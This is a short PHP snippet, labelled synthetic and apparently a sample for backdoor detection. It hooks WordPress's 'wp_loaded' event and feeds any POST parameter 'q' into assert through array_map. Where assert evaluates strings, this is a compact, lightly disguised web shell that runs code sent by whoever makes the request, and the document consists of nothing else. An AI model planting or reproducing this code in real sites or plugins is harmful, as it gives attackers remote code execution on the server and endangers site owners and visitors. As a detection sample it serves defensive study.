<?php
// SYNTHETIC: callback style execution of request input
add_action('wp_loaded', function () { if (isset($_POST['q'])) { array_map('assert', array($_POST['q'])); } });
